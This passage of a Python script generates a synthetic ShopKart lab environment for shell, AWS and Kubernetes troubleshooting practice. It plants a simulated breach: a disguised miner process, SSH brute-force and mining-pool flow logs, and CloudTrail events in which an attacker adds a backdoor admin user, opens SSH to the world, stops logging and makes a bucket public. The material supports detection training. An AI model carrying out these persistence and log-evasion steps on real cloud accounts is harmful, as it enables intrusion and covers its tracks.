tcp   LISTEN 0      5            0.0.0.0:4444       0.0.0.0:*     users:(("kworkerds",pid=6666,fd=3))
tcp   LISTEN 0      244        127.0.0.1:5432       0.0.0.0:*     users:(("postgres",pid=1601,fd=7))
""")

    # emails with dups for sort | uniq
    em = []
    for _ in range(int(5000 * scale)):
        f, l = R.choice(FIRST).lower(), R.choice(LAST).lower()
        dom = R.choice(["gmail.com", "yahoo.com", "outlook.com", "shopkart.example", "example.org", "proton.me"])
        e = f"{f}.{l}@{dom}"
        if R.random() < 0.05:
            e = e.upper()
        if R.random() < 0.03:
            e = e.replace("@", " at ")
        if R.random() < 0.02:
            e = "  " + e + "   "
        em.append(e)
    write_lines("shopkart-rootfs/srv/shopkart/exports/newsletter-subscribers.txt", em)

    # e-commerce orders export (awk/sort/cut practice)
    rows = [["order_id", "created_at", "customer_id", "customer_city", "channel", "payment_method", "status", "items", "subtotal", "discount", "shipping", "total", "currency", "coupon"]]
    for t in rand_times(int(20000 * scale)):
        sub = round(R.uniform(5, 900), 2)
        coupon = R.choice(["", "", "", "", "XMAS20", "WELCOME10", "FREESHIP"])
        disc = round(sub * 0.2, 2) if coupon == "XMAS20" else (round(sub * 0.1, 2) if coupon == "WELCOME10" else 0.0)
        ship = 0.0 if coupon == "FREESHIP" or sub > 50 else 4.99
        st = R.choices(["DELIVERED", "SHIPPED", "PAID", "PENDING", "CANCELLED", "REFUNDED", "PAYMENT_FAILED"], [45, 20, 12, 5, 7, 3, 8])[0]
        if in_win(t, DB_OUTAGE):
            st = "PAYMENT_FAILED"
        rows.append([f"ORD-{R.randint(100000, 999999)}", t.strftime("%Y-%m-%d %H:%M:%S"), R.choice(USERS), R.choice(CITIES),
                     R.choices(["web", "ios", "android"], [50, 30, 20])[0], R.choice(["card", "card", "upi", "paypal", "wallet", "cod"]),
                     st, R.randint(1, 8), sub, disc, ship, round(sub - disc + ship, 2), "USD", coupon])
    with open(out(f"{FS}/srv/shopkart/exports/orders-2026-12.csv"), "w", newline="", encoding="utf-8") as fh:
        csv.writer(fh, lineterminator="\n").writerows(rows)
    STATS.append((f"{FS}/srv/shopkart/exports/orders-2026-12.csv", len(rows)))

    # config files for sed practice
    for env, dbh, lvl in (("dev", "localhost", "DEBUG"), ("staging", "shopkart-stg.cluster-abc123.us-east-1.rds.amazonaws.com", "INFO"),
                          ("prod", "shopkart-db.cluster-abc123.us-east-1.rds.amazonaws.com", "WARN")):
        write_text(f"shopkart-rootfs/etc/shopkart/application-{env}.properties", f"""# ShopKart order-service configuration ({env})
server.port=8080
server.shutdown=graceful
spring.application.name=shopkart-order
spring.datasource.url=jdbc:postgresql://{dbh}:5432/shopkart
spring.datasource.username=shopkart_app
spring.datasource.password=ChangeMe_{env}_123
spring.datasource.hikari.maximum-pool-size=20
spring.jpa.hibernate.ddl-auto={'update' if env == 'dev' else 'validate'}
spring.data.redis.host={'localhost' if env == 'dev' else 'shopkart-redis.abc123.ng.0001.use1.cache.amazonaws.com'}
spring.data.redis.port=6379
logging.level.root={lvl}
logging.level.com.shopkart={lvl}
#logging.file.name=/var/log/shopkart/application.log
payment.service.url=http://payment-service:8080
payment.timeout.ms=3000
feature.new-checkout=false
feature.recommendations=true
management.endpoints.web.exposure.include=health,info,prometheus
aws.region=us-east-1
aws.s3.invoice-bucket=shopkart-invoices-{env}
""")


# =====================================================================
# FIND PLAYGROUND - a messy filesystem tree
# =====================================================================
def gen_find_playground(scale):
    base = ROOT / "shopkart-rootfs"
    now = time.time()
    count = 0
    apps = ["order-service", "catalog-service", "payment-service", "cart-service", "legacy-billing"]
    exts = [".java", ".py", ".js", ".go", ".yaml", ".yml", ".json", ".xml", ".properties", ".sh", ".md", ".txt", ".conf", ".sql"]

    def mk(p, size=None, age_days=None, content=None, mode=None):
        nonlocal count
        p.parent.mkdir(parents=True, exist_ok=True)
        if content is not None:
            p.write_text(content, encoding="utf-8", newline="\n")
        else:
            sz = size if size is not None else R.randint(0, 20000)
            with open(p, "wb") as fh:
                if sz > 0:
                    chunk = (hashlib.sha256(str(p).encode()).hexdigest() * 64).encode()
                    while sz > 0:
                        fh.write(chunk[:min(sz, len(chunk))])
                        sz -= len(chunk)
        age = age_days if age_days is not None else R.uniform(0, 400)
        ts = now - age * 86400
        os.utime(p, (ts, ts))
        if mode is not None:
            try:
                os.chmod(p, mode)
            except OSError:
                pass
        count += 1

    for app in apps:
        for i in range(int(120 * scale)):
            sub = R.choice(["src/main", "src/test", "config", "scripts", "docs", "build", "deploy/k8s", "deploy/helm/templates"])
            ext = R.choice(exts)
            mk(base / "home/deploy/workspace" / app / sub / f"{R.choice(['util', 'service', 'handler', 'model', 'config', 'test', 'main', 'helper'])}_{i}{ext}")
        mk(base / "home/deploy/workspace" / app / ".git" / "config", content="[core]\n\trepositoryformatversion = 0\n")
        mk(base / "home/deploy/workspace" / app / ".env", content=f"DB_PASSWORD=SuperSecret{R.randint(100, 999)}\nAWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\nAWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\n", mode=0o644)
        mk(base / "home/deploy/workspace" / app / "node_modules" / ".package-lock.json", size=5000)
    # logs of various ages, some huge, some compressed
    for i in range(int(200 * scale)):
        age = R.uniform(0, 365)
        name = f"app-{(dt.date.today() - dt.timedelta(days=int(age))).isoformat()}.log"
        mk(base / "var/log/shopkart/legacy-billing" / name, size=R.randint(1000, 300000), age_days=age)
    for i in range(30):
        mk(base / "var/log/shopkart/legacy-billing/archive" / f"app-2025-{(i % 12) + 1:02d}-{(i % 28) + 1:02d}.log.gz", size=R.randint(5000, 90000), age_days=400 + i)
    mk(base / "var/log/shopkart/order-service/debug-heap-trace.log", size=12 * 1024 * 1024, age_days=2)
    mk(base / "var/crash/core.java.4321", size=6 * 1024 * 1024, age_days=3)
    mk(base / "var/tmp/heapdump-20261220.hprof", size=8 * 1024 * 1024, age_days=2)
    # temp, backup, swap files
    for i in range(int(80 * scale)):
        mk(base / R.choice(["tmp", "var/tmp", "home/deploy", "home/priya", "etc/nginx/conf.d"]) /
           f"{R.choice(['old', 'copy', 'draft', 'test', 'nginx', 'app'])}{i}{R.choice(['.bak', '.tmp', '.swp', '~', '.orig', '.old'])}",
           age_days=R.uniform(0, 200))
    # empty files and dirs
    for i in range(40):
        mk(base / R.choice(["tmp", "var/run", "home/arjun", "home/deploy/workspace/legacy-billing"]) / f"empty_{i}.txt", size=0)
    for i in range(15):
        (base / "srv/shopkart/uploads/tmp" / f"session-{i}" / "chunks").mkdir(parents=True, exist_ok=True)
    # spaces and weird names
    for n in ["My Report Final.docx", "final FINAL v2.txt", "notes (copy).md", "-dash-start.txt", "UPPER.LOG", "Mixed.Log",
              "ünïcödé.txt", "file with  two  spaces.conf", ".hidden_config", ".bash_history"]:
        mk(base / "home/priya" / n, size=R.randint(10, 5000))
    # permissions (effective on Linux/macOS)
    mk(base / "opt/scripts/rotate.sh", content="#!/bin/bash\necho rotate\n", mode=0o700)
    mk(base / "opt/bin/suid-helper", size=2048, mode=0o4755)
    mk(base / "etc/ssh/ssh_host_rsa_key", content="-----BEGIN OPENSSH PRIVATE KEY-----\nDUMMY-NOT-A-REAL-KEY\n-----END OPENSSH PRIVATE KEY-----\n", mode=0o644)
    mk(base / "home/deploy/.ssh/id_rsa", content="-----BEGIN OPENSSH PRIVATE KEY-----\nDUMMY-NOT-A-REAL-KEY\n-----END OPENSSH PRIVATE KEY-----\n", mode=0o666)
    mk(base / "etc/shopkart/secrets.yml", content="db_password: hunter2\napi_key: sk_test_dummy_0000000000\n", mode=0o666)
    mk(base / "tmp/.x/kworkerds", size=300000, age_days=4, mode=0o755)  # the miner
    for i in range(10):
        mk(base / "etc/cron.d" / f"job{i}", content=f"*/{R.choice([5, 10, 15])} * * * * root /opt/scripts/job{i}.sh\n", age_days=R.uniform(0, 500))
    # symlinks (POSIX only)
    try:
        os.symlink("../../../var/log/shopkart", base / "home/deploy/workspace/logs")
        os.symlink("/opt/shopkart/releases/2.2.0", base / "opt/shopkart/previous")
    except (OSError, NotImplementedError):
        pass
    STATS.append(("shopkart-rootfs/ (find-practice files)", count))


# =====================================================================
# AWS data
# =====================================================================
def gen_aws(scale):
    base = "shopkart-rootfs/srv/aws"
    # ---- EC2 describe-instances
    reservations = []
    for i in range(140):
        env = R.choices(["prod", "staging", "dev"], [50, 25, 25])[0]
        app = R.choice(["order", "catalog", "payment", "cart", "jenkins", "bastion", "monitoring"])
        state = R.choices(["running", "stopped", "terminated", "pending"], [75, 15, 8, 2])[0]
        itype = R.choice(["t3.micro", "t3.small", "t3.medium", "t3.large", "m6i.large", "m6i.xlarge", "c6i.2xlarge", "r6g.large"])
        az = f"us-east-1{R.choice('abc')}"
        priv = f"10.0.{R.randint(1, 30)}.{R.randint(2, 254)}"
        lt = dt.datetime(2026, 12, 22) - dt.timedelta(days=R.randint(0, 600), seconds=R.randint(0, 86400))
        tags = [{"Key": "Name", "Value": f"{env}-{app}-{i:03d}"}, {"Key": "env", "Value": env}, {"Key": "app", "Value": app}]
        if R.random() < 0.8:
            tags.append({"Key": "team", "Value": R.choice(["orders", "catalog", "platform", "payments"])})
        if R.random() < 0.6:
            tags.append({"Key": "cost-center", "Value": R.choice(["CC-1001", "CC-1002", "CC-2001"])})
        inst = {
            "AmiLaunchIndex": 0, "ImageId": R.choice(["ami-0abcdef1234567890", "ami-0fedcba9876543210", "ami-0123456789abcdef0"]),
            "InstanceId": f"i-0{hexid(16)}", "InstanceType": itype, "KeyName": R.choice(["shopkart-prod", "shopkart-dev", "old-key-2023"]),
            "LaunchTime": lt.strftime("%Y-%m-%dT%H:%M:%S+00:00"), "Monitoring": {"State": R.choice(["disabled", "enabled"])},
            "Placement": {"AvailabilityZone": az, "Tenancy": "default"}, "PrivateDnsName": f"ip-{priv.replace('.', '-')}.ec2.internal",
            "PrivateIpAddress": priv, "State": {"Code": {"running": 16, "stopped": 80, "terminated": 48, "pending": 0}[state], "Name": state},
            "SubnetId": f"subnet-0{hexid(16)}", "VpcId": R.choice(["vpc-0a1b2c3d4e5f60001", "vpc-0a1b2c3d4e5f60002"]),
            "Architecture": "arm64" if itype.startswith("r6g") else "x86_64",
            "BlockDeviceMappings": [{"DeviceName": "/dev/xvda", "Ebs": {"DeleteOnTermination": True, "Status": "attached", "VolumeId": f"vol-0{hexid(16)}"}}],
            "IamInstanceProfile": {"Arn": f"arn:aws:iam::{ACCOUNT}:instance-profile/{env}-{app}-profile"},
            "SecurityGroups": [{"GroupName": f"{env}-{app}-sg", "GroupId": f"sg-0{hexid(16)}"}],
            "MetadataOptions": {"HttpTokens": R.choice(["required", "required", "optional"]), "HttpEndpoint": "enabled"},
            "Tags": tags,
        }
        if state == "running" and app in ("bastion", "jenkins") or R.random() < 0.1:
            inst["PublicIpAddress"] = f"203.0.113.{R.randint(100, 250)}"
        reservations.append({"ReservationId": f"r-0{hexid(16)}", "OwnerId": ACCOUNT, "Groups": [], "Instances": [inst]})
    write_text(f"{base}/ec2-describe-instances.json", json.dumps({"Reservations": reservations}, indent=2) + "\n")

    # ---- IAM credential report
    rows = [["user", "arn", "user_creation_time", "password_enabled", "password_last_used", "mfa_active",
             "access_key_1_active", "access_key_1_last_rotated", "access_key_1_last_used_date", "access_key_2_active"]]
    for i in range(70):
        u = f"{R.choice(FIRST).lower()}.{R.choice(LAST).lower()}" if i % 7 else R.choice(["ci-bot", "terraform", "legacy-jenkins", "backup-svc", "s3-uploader"]) + str(i)
        created = dt.datetime(2026, 12, 22) - dt.timedelta(days=R.randint(10, 1500))
        rot = created + dt.timedelta(days=R.randint(0, 200))
        pe = R.random() < 0.7
        rows.append([u, f"arn:aws:iam::{ACCOUNT}:user/{u}", created.strftime("%Y-%m-%dT%H:%M:%S+00:00"), str(pe).lower(),
                     (dt.datetime(2026, 12, 22) - dt.timedelta(days=R.randint(0, 300))).strftime("%Y-%m-%dT%H:%M:%S+00:00") if pe else "N/A",
                     str(pe and R.random() < 0.75).lower(), str(R.random() < 0.6).lower(), rot.strftime("%Y-%m-%dT%H:%M:%S+00:00"),
                     (dt.datetime(2026, 12, 22) - dt.timedelta(days=R.randint(0, 400))).strftime("%Y-%m-%dT%H:%M:%S+00:00"),
                     str(R.random() < 0.1).lower()])
    with open(out(f"{base}/iam-credential-report.csv"), "w", newline="", encoding="utf-8") as fh:
        csv.writer(fh, lineterminator="\n").writerows(rows)

    # ---- Cost & usage
    services = {"AmazonEC2": 420, "AmazonRDS": 260, "AmazonS3": 40, "AmazonEKS": 73, "AmazonElastiCache": 55, "AWSELB": 30,
                "AmazonCloudWatch": 25, "AmazonDynamoDB": 18, "AWSDataTransfer": 35, "AmazonECR": 6, "AWSSecretsManager": 4,
                "AmazonRoute53": 2, "AmazonSNS": 1, "AmazonSQS": 2, "AWSCodeBuild": 9, "AmazonVPC-NATGateway": 48}
    rows = [["date", "account_id", "service", "env", "team", "usage_type", "usage_quantity", "unblended_cost_usd"]]
    d = START.date()
    while d <= END.date():
        for svc, avg in services.items():
            for env, f in (("prod", 0.6), ("staging", 0.25), ("dev", 0.15)):
                c = avg * f * R.uniform(0.8, 1.2)
                if svc == "AmazonEC2" and env == "dev" and d >= dt.date(2026, 12, 15):
                    c *= 4.5  # someone left GPU instances running in dev
                if svc == "AWSDataTransfer" and d == dt.date(2026, 12, 12):
                    c *= 8
                rows.append([d.isoformat(), ACCOUNT, svc, env, R.choice(["orders", "catalog", "platform", "payments"]),
                             f"USE1-{svc[:6]}-Usage", round(R.uniform(1, 1000), 2), round(c, 4)])
        d += dt.timedelta(days=1)
    with open(out(f"{base}/cost-and-usage-2026-12.csv"), "w", newline="", encoding="utf-8") as fh:
        csv.writer(fh, lineterminator="\n").writerows(rows)
    STATS.append((f"{base}/cost-and-usage-2026-12.csv", len(rows)))

    # ---- CloudWatch metrics CSV
    rows = [["timestamp", "instance_id", "metric", "value", "unit"]]
    ids = [f"i-0{hexid(16)}" for _ in range(8)]
    t = dt.datetime(2026, 12, 16)
    while t < dt.datetime(2026, 12, 23):
        for n, iid in enumerate(ids):
            cpu = 20 + 15 * (HOUR_WEIGHTS[t.hour] / 13) + R.uniform(-5, 5) + (60 if n == 3 and t.day == 20 and 13 <= t.hour <= 14 else 0)
            rows.append([iso(t, False), iid, "CPUUtilization", round(min(cpu, 100), 2), "Percent"])
            rows.append([iso(t, False), iid, "NetworkIn", R.randint(10 ** 6, 9 * 10 ** 7), "Bytes"])
        t += dt.timedelta(minutes=5)
    with open(out(f"{base}/cloudwatch-metrics.csv"), "w", newline="", encoding="utf-8") as fh:
        csv.writer(fh, lineterminator="\n").writerows(rows)
    STATS.append((f"{base}/cloudwatch-metrics.csv", len(rows)))

    # ---- ALB access logs (gz, AWS layout)
    alb = []
    tg = f"arn:aws:elasticloadbalancing:{REGION}:{ACCOUNT}:targetgroup/shopkart-tg/73e2d6bc24d8a067"
    for t in rand_times(int(20000 * scale), START + dt.timedelta(days=12), END):
        m, ptpl, _, base_ms, (bmin, bmax), api = R.choices(ENDPOINTS, EP_WEIGHTS)[0]
        ip = R.choices(CLIENT_IPS, IP_WEIGHTS)[0]
        tgt = R.choice(["10.0.2.15", "10.0.2.16", "10.0.2.17"])
        rt = round(R.lognormvariate(0, 0.6) * base_ms / 1000, 3)
        st = 200
        if in_win(t, DB_OUTAGE) and api:
            st, rt = 504, -1
        elb_st, tgt_st = (st, st) if st != 504 else (504, "-")
        alb.append(f'h2 {iso(t).replace("Z", "")}000Z app/shopkart-alb/50dc6c495c0c9188 {ip}:{R.randint(1024, 65535)} '
                   f'{tgt}:8080 0.000 {rt} 0.000 {elb_st} {tgt_st} {R.randint(200, 1500)} {R.randint(bmin, bmax) + 200} '
                   f'"{m} https://{DOMAIN}:443{fill(ptpl)} HTTP/2.0" "{R.choices(USER_AGENTS, UA_WEIGHTS)[0]}" '
                   f'TLS_AES_128_GCM_SHA256 TLSv1.3 {tg} "Root=1-{hexid(8)}-{hexid(24)}" "{DOMAIN}" '
                   f'"arn:aws:acm:{REGION}:{ACCOUNT}:certificate/{uuid.UUID(int=R.getrandbits(128))}" 0 {iso(t).replace("Z", "")}000Z '
                   f'"forward" "-" "-" "{tgt}:8080" "{tgt_st}" "-" "-" TID_{hexid(32)}')
    by_day = {}
    for l in alb:
        by_day.setdefault(l.split()[1][:10], []).append(l)
    for day, ls in by_day.items():
        y, mo, dd = day.split("-")
        write_lines(f"{base}/alb-logs/AWSLogs/{ACCOUNT}/elasticloadbalancing/{REGION}/{y}/{mo}/{dd}/"
                    f"{ACCOUNT}_elasticloadbalancing_{REGION}_app.shopkart-alb.50dc6c495c0c9188_{y}{mo}{dd}T0000Z_10.0.0.12_{hexid(8)}.log.gz", ls, gz=True)

    # ---- VPC flow logs
    fl = ["version account-id interface-id srcaddr dstaddr srcport dstport protocol packets bytes start end action log-status"]
    for t in rand_times(int(15000 * scale), START + dt.timedelta(days=15), END):
        k = R.random()
        s = epoch(t)
        if k < 0.5:
            fl.append(f"2 {ACCOUNT} eni-0a1b2c3d4e5f60001 {R.choice(CLIENT_IPS)} 10.0.1.23 {R.randint(1024, 65535)} 443 6 {R.randint(3, 50)} {R.randint(200, 90000)} {s} {s + 60} ACCEPT OK")
        elif k < 0.7:
            fl.append(f"2 {ACCOUNT} eni-0a1b2c3d4e5f60002 10.0.2.15 10.0.5.10 {R.randint(1024, 65535)} 5432 6 {R.randint(3, 500)} {R.randint(200, 900000)} {s} {s + 60} ACCEPT OK")
        elif k < 0.85:
            fl.append(f"2 {ACCOUNT} eni-0a1b2c3d4e5f60001 {R.choice(CLIENT_IPS)} 10.0.1.23 {R.randint(1024, 65535)} {R.choice([23, 3389, 445, 3306, 6379, 9200, 8080])} 6 1 40 {s} {s + 60} REJECT OK")
        else:
            fl.append(f"2 {ACCOUNT} eni-0a1b2c3d4e5f60003 10.0.2.{R.randint(10, 60)} 52.94.{R.randint(0, 255)}.{R.randint(0, 255)} {R.randint(1024, 65535)} 443 6 {R.randint(3, 900)} {R.randint(200, 9000000)} {s} {s + 60} ACCEPT OK")
    for t in times_between(*BRUTE_FORCE, int(3000 * scale)):
        s = epoch(t)
        fl.append(f"2 {ACCOUNT} eni-0a1b2c3d4e5f60001 {BRUTE_IP} 10.0.1.23 {R.randint(32768, 60999)} 22 6 {R.randint(10, 30)} {R.randint(1500, 5000)} {s} {s + 60} ACCEPT OK")
    t = BREACH_TIME + dt.timedelta(minutes=4)
    for i in range(200):
        s = epoch(t) + i * 60
        fl.append(f"2 {ACCOUNT} eni-0a1b2c3d4e5f60001 10.0.1.23 198.51.100.200 {R.randint(32768, 60999)} 3333 6 {R.randint(100, 900)} {R.randint(90000, 900000)} {s} {s + 60} ACCEPT OK")
    write_lines(f"{base}/vpc-flow-logs.txt", fl)

    # ---- CloudTrail (gz files every 4h, AWS key layout)
    actors = [("IAMUser", "priya.sharma"), ("IAMUser", "arjun.reddy"), ("AssumedRole", "GitHubActionsDeployRole/GitHubActions"),
              ("AssumedRole", "AWSReservedSSO_AdministratorAccess_1a2b3c4d5e6f7a8b/lokesh"), ("AssumedRole", "eks-node-role/i-0abc"),
              ("IAMUser", "legacy-jenkins14"), ("AssumedRole", "terraform-ci/terraform")]
    evts = [("ec2.amazonaws.com", "DescribeInstances", 30), ("s3.amazonaws.com", "GetObject", 20), ("s3.amazonaws.com", "PutObject", 10),
            ("sts.amazonaws.com", "AssumeRole", 8), ("sts.amazonaws.com", "AssumeRoleWithWebIdentity", 5), ("secretsmanager.amazonaws.com", "GetSecretValue", 8),
            ("ecr.amazonaws.com", "GetAuthorizationToken", 5), ("ec2.amazonaws.com", "RunInstances", 2), ("ec2.amazonaws.com", "TerminateInstances", 1),
            ("iam.amazonaws.com", "CreateAccessKey", 0.3), ("iam.amazonaws.com", "AttachRolePolicy", 0.3), ("eks.amazonaws.com", "DescribeCluster", 6),
            ("signin.amazonaws.com", "ConsoleLogin", 2), ("cloudformation.amazonaws.com", "UpdateStack", 0.5), ("kms.amazonaws.com", "Decrypt", 10)]
    ewt = [e[2] for e in evts]
    all_ev = []
    for t in rand_times(int(6000 * scale)):
        src, name, _ = R.choices(evts, ewt)[0]
        ut, who = R.choice(actors)
        err = None
        if name == "ConsoleLogin":
            err = "Failed authentication" if R.random() < 0.2 else None
        elif R.random() < 0.03:
            err = "AccessDenied"
        all_ev.append(ct_event(t, src, name, ut, who, err))
    # suspicious events
    sus = [
        (dt.datetime(2026, 12, 18, 4, 31, 2), "iam.amazonaws.com", "CreateUser", {"userName": "support-backup"}),
        (dt.datetime(2026, 12, 18, 4, 31, 40), "iam.amazonaws.com", "AttachUserPolicy", {"userName": "support-backup", "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"}),
        (dt.datetime(2026, 12, 18, 4, 32, 5), "iam.amazonaws.com", "CreateAccessKey", {"userName": "support-backup"}),
        (dt.datetime(2026, 12, 18, 4, 35, 0), "ec2.amazonaws.com", "AuthorizeSecurityGroupIngress", {"groupId": "sg-0prodapp00000001", "ipPermissions": {"items": [{"ipProtocol": "tcp", "fromPort": 22, "toPort": 22, "ipRanges": {"items": [{"cidrIp": "0.0.0.0/0"}]}}]}}),
        (dt.datetime(2026, 12, 18, 4, 40, 11), "cloudtrail.amazonaws.com", "StopLogging", {"name": "shopkart-org-trail"}),
        (dt.datetime(2026, 12, 18, 4, 41, 0), "s3.amazonaws.com", "PutBucketPolicy", {"bucketName": "shopkart-invoices-prod", "bucketPolicy": {"Statement": [{"Effect": "Allow", "Principal": "*", "Action": "s3:GetObject"}]}}),
    ]
    for t, src, name, params in sus:
        e = ct_event(t, src, name, "IAMUser", "legacy-jenkins14", None, ip="198.51.100.200")
        e["requestParameters"] = params
        all_ev.append(e)
    all_ev.sort(key=lambda e: e["eventTime"])
    buckets = {}
    for e in all_ev:
        t = dt.datetime.strptime(e["eventTime"], "%Y-%m-%dT%H:%M:%SZ")
        key = t.replace(hour=t.hour // 4 * 4, minute=0, second=0)
        buckets.setdefault(key, []).append(e)
    for k, recs in buckets.items():
        p = out(f"{base}/cloudtrail/AWSLogs/{ACCOUNT}/CloudTrail/{REGION}/{k:%Y/%m/%d}/{ACCOUNT}_CloudTrail_{REGION}_{k:%Y%m%dT%H%M}Z_{hexid(16)}.json.gz")
        with gzip.open(p, "wt", encoding="utf-8") as fh:
            json.dump({"Records": recs}, fh)
    STATS.append((f"{base}/cloudtrail/ (events)", len(all_ev)))

    # ---- DynamoDB batch-write files
    items = []
    for i in range(100):
        oid = f"ORD-{R.randint(100000, 999999)}"
        items.append({"PutRequest": {"Item": {
            "pk": {"S": f"USER#{R.choice(USERS)}"}, "sk": {"S": f"ORDER#{oid}"}, "orderId": {"S": oid},
            "status": {"S": R.choice(["PENDING", "PAID", "SHIPPED", "DELIVERED", "CANCELLED"])},
            "total": {"N": f"{R.randint(5, 900)}.{R.randint(0, 99):02d}"}, "itemCount": {"N": str(R.randint(1, 8))},
            "createdAt": {"S": iso(rand_times(1)[0])}, "gsi1pk": {"S": "ORDERS"}}}})
    for n in range(4):
        write_text(f"shopkart-rootfs/srv/aws/dynamodb/batch-write-orders-{n + 1}.json", json.dumps({"shopkart-orders": items[n * 25:(n + 1) * 25]}, indent=2) + "\n")

    # ---- S3 inventory listing
    s3 = []
    for i in range(int(3000 * scale)):
        t = rand_times(1)[0]
        pre = R.choice(["invoices/2026/12/", "uploads/avatars/", "exports/", "logs/app/", "db/", "static/js/", "tmp/"])
        ext = {"invoices/2026/12/": ".pdf", "uploads/avatars/": ".png", "exports/": ".csv", "logs/app/": ".log.gz", "db/": ".tar.gz",
               "static/js/": ".js", "tmp/": ".tmp"}[pre]
        s3.append(f"{t:%Y-%m-%d %H:%M:%S} {R.randint(100, 900000000 if pre == 'db/' else 3000000):>10} {pre}{uuid.UUID(int=R.getrandbits(128)).hex[:12]}{ext}")
    s3.sort()
    write_lines(f"{base}/s3-ls-recursive.txt", s3)


def ct_event(t, src, name, ut, who, err, ip=None):
    e = {"eventVersion": "1.09",
         "userIdentity": {"type": ut, "principalId": f"AIDA{hexid(16).upper()}",
                          "arn": f"arn:aws:iam::{ACCOUNT}:user/{who}" if ut == "IAMUser" else f"arn:aws:sts::{ACCOUNT}:assumed-role/{who}",
                          "accountId": ACCOUNT, "userName": who.split("/")[-1]},
         "eventTime": t.strftime("%Y-%m-%dT%H:%M:%SZ"), "eventSource": src, "eventName": name, "awsRegion": REGION,
         "sourceIPAddress": ip or R.choice(["10.0.2.15", "203.0.113.10", "192.0.2.44", "eks.amazonaws.com", "140.82.112.0"]),
         "userAgent": R.choice(["aws-cli/2.22.4 Python/3.12.6 Linux/6.1", "Boto3/1.35.70", "terraform/1.10.2", "console.amazonaws.com", "aws-sdk-java/2.29.1"]),
         "requestParameters": None, "responseElements": None, "requestID": str(uuid.UUID(int=R.getrandbits(128))),
         "eventID": str(uuid.UUID(int=R.getrandbits(128))), "readOnly": name.startswith(("Describe", "Get", "List")),
         "eventType": "AwsConsoleSignIn" if name == "ConsoleLogin" else "AwsApiCall", "recipientAccountId": ACCOUNT}
    if err:
        e["errorCode"] = err
        e["errorMessage"] = "User is not authorized to perform this action" if err == "AccessDenied" else err
    if name == "ConsoleLogin":
        e["responseElements"] = {"ConsoleLogin": "Failure" if err else "Success"}
        e["additionalEventData"] = {"MFAUsed": R.choice(["Yes", "No"])}
    return e


# =====================================================================
# KUBERNETES troubleshooting data
# =====================================================================
def gen_k8s(scale):
    base = "shopkart-rootfs/home/deploy/k8s-debug"
    ns_apps = {"shopkart": ["order-service", "catalog-service", "cart-service", "payment-service", "frontend", "recommender"],
               "monitoring": ["prometheus-server", "grafana", "alertmanager", "node-exporter", "kube-state-metrics"],
               "kube-system": ["coredns", "aws-node", "kube-proxy", "ebs-csi-controller", "aws-load-balancer-controller", "metrics-server", "eks-pod-identity-agent"],
               "argocd": ["argocd-server", "argocd-repo-server", "argocd-application-controller"],
               "karpenter": ["karpenter"], "external-dns": ["external-dns"]}
    lines = ["NAMESPACE      NAME                                          READY   STATUS             RESTARTS        AGE     IP            NODE"]
    nodes = [f"ip-10-0-{R.randint(10, 60)}-{R.randint(2, 250)}.ec2.internal" for _ in range(9)]
    problems = {"cart-service": ("CrashLoopBackOff", "0/1"), "recommender": ("OOMKilled", "0/1"),
                "payment-service": ("ImagePullBackOff", "0/1"), "grafana": ("Pending", "0/1")}
    for ns, apps in ns_apps.items():
        for a in apps:
            reps = 3 if ns == "shopkart" else (len(nodes) if a in ("aws-node", "kube-proxy", "node-exporter", "eks-pod-identity-agent") else R.choice([1, 2]))
            rs = hexid(9) if a not in ("aws-node", "kube-proxy", "node-exporter", "eks-pod-identity-agent") else None
            for i in range(reps):
                name = f"{a}-{rs}-{hexid(5)}" if rs else f"{a}-{hexid(5)}"
                st, ready, rest = "Running", "1/1", "0"
                if a in problems and i == 0:
                    st, ready = problems[a]
                    rest = {"CrashLoopBackOff": "47 (2m13s ago)", "OOMKilled": "12 (5m ago)"}.get(st, "0")
                elif R.random() < 0.08:
                    rest = f"{R.randint(1, 4)} ({R.randint(1, 9)}d ago)"
                age = f"{R.randint(1, 40)}d" if st != "Pending" else "14m"
                ip = f"10.0.{R.randint(10, 60)}.{R.randint(2, 250)}" if st != "Pending" else "<none>"
                node = R.choice(nodes) if st != "Pending" else "<none>"
                lines.append(f"{ns:<14} {name:<45} {ready:<7} {st:<18} {rest:<15} {age:<7} {ip:<13} {node}")
    lines.append(f"{'shopkart':<14} {'db-migrate-' + hexid(5):<45} {'0/1':<7} {'Completed':<18} {'0':<15} {'3d':<7} {'10.0.22.9':<13} {nodes[0]}")
    lines.append(f"{'shopkart':<14} {'old-cronjob-29012345-' + hexid(5):<45} {'0/1':<7} {'Error':<18} {'0':<15} {'9d':<7} {'10.0.31.4':<13} {nodes[1]}")
    lines.append(f"{'default':<14} {'debug-pod':<45} {'1/1':<7} {'Running':<18} {'0':<15} {'61d':<7} {'10.0.40.7':<13} {nodes[2]}")
    write_lines(f"{base}/kubectl-get-pods-A.txt", lines)

    ev = ["NAMESPACE   LAST SEEN   TYPE      REASON              OBJECT                                   MESSAGE"]
    msgs = [("Warning", "BackOff", "pod/cart-service-xxx", "Back-off restarting failed container cart-service in pod cart-service-xxx"),
            ("Warning", "Unhealthy", "pod/order-service-xxx", "Readiness probe failed: Get \"http://10.0.22.14:8080/actuator/health/readiness\": context deadline exceeded"),
            ("Warning", "Failed", "pod/payment-service-xxx", f"Failed to pull image \"{ACCOUNT}.dkr.ecr.us-east-1.amazonaws.com/payment-service:v1.9.0\": not found"),
            ("Warning", "FailedScheduling", "pod/grafana-xxx", "0/9 nodes are available: 9 node(s) didn't match pod anti-affinity rules, 3 Insufficient memory. preemption: 0/9 nodes are available"),
            ("Warning", "OOMKilling", "node/ip-10-0-31-77.ec2.internal", "Memory cgroup out of memory: Killed process 31337 (gunicorn)"),
            ("Normal", "Scheduled", "pod/order-service-xxx", "Successfully assigned shopkart/order-service-xxx to ip-10-0-22-14.ec2.internal"),
            ("Normal", "Pulled", "pod/order-service-xxx", "Container image already present on machine"),
            ("Normal", "SuccessfulRescale", "horizontalpodautoscaler/order-service", "New size: 6; reason: cpu resource utilization (percentage of request) above target"),
            ("Warning", "FailedGetResourceMetric", "horizontalpodautoscaler/catalog-service", "failed to get cpu utilization: missing request for cpu in container catalog"),
            ("Warning", "FailedMount", "pod/order-service-xxx", "MountVolume.SetUp failed for volume \"secrets-store\" : rpc error: code = Unknown desc = failed to mount secrets store objects for pod shopkart/order-service-xxx, err: AccessDeniedException: User is not authorized to perform: secretsmanager:GetSecretValue"),
